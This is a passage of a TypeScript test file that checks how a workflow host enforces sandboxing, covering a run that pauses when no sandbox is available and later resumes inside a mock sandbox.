  try {
    const { host: noBoxHost } = await serveHost(
      { box: "user-only", sandbox: unavailableSandbox("srt"), parkAfterMs: 20 },
      [],
      temp.path,
      clock,
    );
    clock.advance(1_000);
    await eventually(
      async () => (await workflowStatusPaused(noBoxHost, started.run)) !== undefined,
      20_000,
      "run did not pause with sandbox-required on cold wake",
    );
    const paused = await workflowStatusPaused(noBoxHost, started.run);
    expect(paused?.reason).toContain("sandbox-required");
    expect(spawns).toHaveLength(0);
    await noBoxHost.close();
    hosts.splice(hosts.indexOf(noBoxHost), 1);

    // 3. Restart under `box: "user-only"` WITH a recording sandbox and resume -> finishes strictly boxed!
    const { sandbox: mockBox, launches } = recordingSandbox();
    const { host: boxedHost } = await serveHost(
      { box: "user-only", sandbox: mockBox, parkAfterMs: 20 },
      [],
      temp.path,
      clock,
    );
    await boxedHost.call(workflowResume, { run: started.run, choice: "retry" });
    const done = await boxedHost.call(workflowWait, { run: started.run, timeoutMs: 20_000 });
    expect(done.outcome).toEqual({ status: "done", result: "woke-up" });
    expect(launches.length).toBeGreaterThanOrEqual(1);
    expect(spawns.every((s) => s.sandbox === "srt")).toBe(true);
  } finally {
    unlisten();
  }
}, 60_000);

async function workflowStatusPaused(host: Host, run: string): Promise<{ reason?: string } | undefined> {
  const status = await host.call(workflowWait, { run, timeoutMs: 200 });
  return status.state === "paused" ? status : undefined;
}

test("useSandbox override also works with default sandbox name under box: user-only", async () => {
  const { sandbox: mockBox, launches } = recordingSandbox({ name: "srt" });
  const restore = useSandbox("srt", mockBox);
  try {
    const { host, home } = await serveHost({ box: "user-only" });
    const file = await writeScript(home, "default-srt-mock.ts", [
      'export default workflow({ description: "Default srt mock test", output: z.string() }, async () => "boxed-default");',
    ]);
    const res = await host.call(workflowStart, { file, wait: true, timeoutMs: 20_000 });
    expect(res.outcome).toEqual({ status: "done", result: "boxed-default" });
    expect(launches.length).toBeGreaterThanOrEqual(2);
  } finally {
    restore();
  }
}, 60_000);
